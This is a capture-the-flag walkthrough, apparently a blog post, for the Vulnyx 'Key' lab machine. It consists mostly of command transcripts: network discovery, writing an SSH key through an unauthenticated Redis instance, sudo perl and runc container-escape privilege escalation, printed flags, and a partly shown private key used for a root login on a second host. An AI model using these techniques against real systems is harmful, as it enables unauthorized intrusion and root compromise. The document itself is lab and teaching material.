---
date: 2024-11-17T19:50:51+08:00
title : 'Vulnyx-Key'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ ping6 -I eth2 -c 5 ff02::1
ping6: Warning: IPv6 link-local address on ICMP datagram socket may require ifname or scope-id => use: address%<ifname|scope-id>
ping6: Warning: source address might be selected on device other than: eth2
PING ff02::1 (ff02::1) from :: eth2: 56 data bytes
64 bytes from fe80::20c:29ff:fe7d:fd88%eth2: icmp_seq=1 ttl=64 time=0.141 ms
64 bytes from fe80::a00:27ff:fe0f:a74f%eth2: icmp_seq=1 ttl=64 time=1.32 ms
64 bytes from fe80::b01c:85ff:fe54:58e8%eth2: icmp_seq=1 ttl=254 time=13.8 ms
64 bytes from fe80::bc1e:56ff:feff:7dac%eth2: icmp_seq=1 ttl=64 time=21.4 ms
64 bytes from fe80::10d2:cbff:fe59:4317%eth2: icmp_seq=1 ttl=64 time=149 ms

$ nmap -sT -sV -O -sC -6 -p 22,80,6379 fe80::a00:27ff:fe0f:a74f%eth2 -o nmapscan/nmap_v6_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.54 ((Debian))
6379/tcp open  redis   Redis key-value store 6.0.16
MAC Address: 08:00:27:0F:A7:4F (Oracle VirtualBox virtual NIC)
Device type: general purpose
Running: Linux 4.X
OS CPE: cpe:/o:linux:linux_kernel:4.19
OS details: Linux 4.19
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| address-info:
|   IPv6 EUI-64:
|     MAC address:
|       address: 08:00:27:0f:a7:4f
|_      manuf: Oracle VirtualBox virtual NIC

$ redis-cli -h fe80::a00:27ff:fe0f:a74f%eth2 2 -p 6379
[fe80::a00:27ff:fe0f:a74f%eth2]:6379>

[fe80::a00:27ff:fe0f:a74f%eth2]:6379> config get *
285) "dir"
286) "/home/dick"
287) "save"

$ (echo -e "\n\n"; cat ~/.ssh/id_rsa.pub; echo -e "\n\n") > spaced_key.txt
$ cat spaced_key.txt | redis-cli -h fe80::a00:27ff:fe0f:a74f%eth2 -p 6379 -x set ssh_key
OK

[fe80::a00:27ff:fe0f:a74f%eth2]:6379> config set dir /home/dick/.ssh
OK
[fe80::a00:27ff:fe0f:a74f%eth2]:6379> config set dbfilename "authorized_keys"
OK
[fe80::a00:27ff:fe0f:a74f%eth2]:6379> save
OK

$ ssh -i ~/.ssh/id_rsa dick@192.168.31.229
Linux MiWiFi-RD04-srv 5.10.0-16-amd64 #1 SMP Debian 5.10.127-1 (2022-06-30) x86_64
Last login: Sun May 21 19:09:56 2023 from 192.168.1.10
dick@MiWiFi-RD04-srv:~$ id
uid=1000(dick) gid=1000(dick) grupos=1000(dick)

dick@MiWiFi-RD04-srv:~$ cat user.txt
c58f5b2a916dc3287ec6901777ba7912


dick@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for dick on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User dick may run the following commands on MiWiFi-RD04-srv:
    (gary) NOPASSWD: /usr/bin/perl
dick@MiWiFi-RD04-srv:~$ sudo -u gary perl -e 'exec "/bin/bash";'
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
gary@MiWiFi-RD04-srv:/home/dick$ id
uid=1001(gary) gid=1001(gary) grupos=1001(gary)

gary@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for gary on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User gary may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/runc

gary@MiWiFi-RD04-srv:~$ sudo runc
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
NAME:
   runc - Open Container Initiative runtime

runc is a command line client for running applications packaged according to
the Open Container Initiative (OCI) format and is a compliant implementation of the
Open Container Initiative specification.

runc integrates well with existing process supervisors to provide a production
container runtime environment for applications. It can be used with your
existing process monitoring tools and the container will be spawned as a
direct child of the process supervisor.

Containers are configured using bundles. A bundle for a container is a directory
that includes a specification file named "config.json" and a root filesystem.
The root filesystem contains the contents of the container.

To start a new instance of a container:

    # runc run [ -b bundle ] <container-id>

Where "<container-id>" is your name for the instance of the container that you
are starting. The name you provide for the container instance must be unique on
your host. Providing the bundle directory using "-b" is optional. The default
value for "bundle" is the current directory.

USAGE:
   runc [global options] command [command options] [arguments...]

VERSION:
   1.0.0~rc93+ds1
commit: 1.0.0~rc93+ds1-5+deb11u2
spec: 1.0.2-dev
go: go1.15.15
libseccomp: 2.5.1

COMMANDS:
   checkpoint  checkpoint a running container
   create      create a container
   delete      delete any resources held by the container often used with detached container
   events      display container events such as OOM notifications, cpu, memory, and IO usage statistics
   exec        execute new process inside the container
   init        initialize the namespaces and launch the process (do not call it outside of runc)
   kill        kill sends the specified signal (default: SIGTERM) to the container's init process
   list        lists containers started by runc with the given root
   pause       pause suspends all processes inside the container
   ps          ps displays the processes running inside a container
   restore     restore a container from a previous checkpoint
   resume      resumes all processes that have been previously paused
   run         create and run a container
   spec        create a new specification file
   start       executes the user defined process in a created container
   state       output the state of a container
   update      update container resource constraints
   help, h     Shows a list of commands or help for one command

GLOBAL OPTIONS:
   --debug             enable debug output for logging
   --log value         set the log file path where internal debug information is written
   --log-format value  set the format used by logs ('text' (default), or 'json') (default: "text")
   --root value        root directory for storage of container state (this should be located in tmpfs) (default: "/run/runc")
   --criu value        path to the criu binary used for checkpoint and restore (default: "criu")
   --systemd-cgroup    enable systemd cgroup support, expects cgroupsPath to be of form "slice:prefix:name" for e.g. "system.slice:runc:434234"
   --rootless value    ignore cgroup permission errors ('true', 'false', or 'auto') (default: "auto")
   --help, -h          show help
   --version, -v       print the version

gary@MiWiFi-RD04-srv:~$ runc spec
gary@MiWiFi-RD04-srv:~$ nano config.json
```

在mount的部分写入

```text
{
    "type": "bind",
    "source": "/",
    "destination": "/",
    "options": [
        "rbind",
        "rw",
        "rprivate"
    ]
},

gary@MiWiFi-RD04-srv:~$ mkdir rootfs

gary@MiWiFi-RD04-srv:~$ sudo runc run demo
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
# id
uid=0(root) gid=0(root) groups=0(root)

root@runc:~# cat root.txt
c4fe6806da41e3087eff3c01b1a98d5f
```

给了逃逸的私钥

```text
root@ubuntu:~# cat .ssh/id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEAzhi8CwvvtsKmKafXglHqWyCTjiy4wSfUkwGlQkJ+flYthTVBAJ/L
...
cL40NAQDN+gR4DCPO5tmc/uojQm9Guhd7o8dQKAitjy6jrW+xDvtHNWl0gzKKZm3ndlwp7
re+b97O6LhCm7mQ79hVX8mAyk2/p129bzwGPtsSK3zB7zLksEKj0AlEEfiifyMjS9gNq0e
EkGwPez9XGBEUAAAALcm9vdEB1YnVudHU=
-----END OPENSSH PRIVATE KEY-----

$ ping6 -I eth0 -c 5 ff02::1
ping6: Warning: IPv6 link-local address on ICMP datagram socket may require ifname or scope-id => use: address%<ifname|scope-id>
ping6: Warning: source address might be selected on device other than: eth0
PING ff02::1 (ff02::1) from :: eth0: 56 data bytes
64 bytes from fe80::20c:29ff:fe09:4b2d%eth0: icmp_seq=1 ttl=64 time=0.064 ms
64 bytes from fe80::a00:27ff:feff:141a%eth0: icmp_seq=1 ttl=64 time=1.71 ms
64 bytes from fe80::1%eth0: icmp_seq=1 ttl=64 time=7.19 ms
64 bytes from fe80::20c:29ff:fe09:4b2d%eth0: icmp_seq=2 ttl=64 time=0.061 ms
64 bytes from fe80::a00:27ff:feff:141a%eth0: icmp_seq=2 ttl=64 time=0.850 ms
64 bytes from fe80::1%eth0: icmp_seq=2 ttl=64 time=2.57 ms
64 bytes from fe80::20c:29ff:fe09:4b2d%eth0: icmp_seq=3 ttl=64 time=0.042 ms
64 bytes from fe80::a00:27ff:feff:141a%eth0: icmp_seq=3 ttl=64 time=1.38 ms
64 bytes from fe80::1%eth0: icmp_seq=3 ttl=64 time=5.33 ms
^C
--- ff02::1 ping statistics ---
3 packets transmitted, 3 received, +6 duplicates, 0% packet loss, time 2003ms
rtt min/avg/max/mdev = 0.042/2.132/7.189/2.387 ms


[9:30:22] dingtom:~ $ ping 192.168.1.37
PING 192.168.1.37 (192.168.1.37) 56(84) bytes of data.
64 bytes from 192.168.1.37: icmp_seq=1 ttl=64 time=1.06 ms
64 bytes from 192.168.1.37: icmp_seq=2 ttl=64 time=0.795 ms
^C
--- 192.168.1.37 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 0.795/0.929/1.063/0.134 ms


$ chmod 600 id_rsa; ssh -i id_rsa root@fe80::a00:27ff:feff:141a%eth0
root@airbind:~# id
uid=0(root) gid=0(root) groupes=0(root)

root@airbind:~# cat root.txt
2bd693135712f88726c22770278a2dcf
```
